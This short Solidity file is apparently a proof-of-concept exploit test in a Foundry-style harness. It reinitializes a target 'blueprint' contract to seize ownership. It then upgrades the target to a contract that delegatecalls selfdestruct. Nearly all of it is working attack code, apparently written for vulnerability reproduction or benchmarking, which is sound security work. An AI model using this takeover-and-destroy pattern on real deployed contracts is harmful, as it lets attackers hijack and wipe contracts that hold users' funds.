// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Destroyer_9014_L03_r1 {
    function destroy() external {
        selfdestruct(payable(msg.sender));
    }
}

contract Exploit_9014_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        // Step 1: attacker attempts to reinitialize and take ownership
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize did not succeed");

        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        // Step 2: deploy malicious implementation and upgrade+delegatecall selfdestruct
        Destroyer_9014_L03_r1 d = new Destroyer_9014_L03_r1();
        vm.prank(attacker);
        blueprint.upgradeToAndCall(address(d), abi.encodeWithSignature("destroy()"));
    }
}
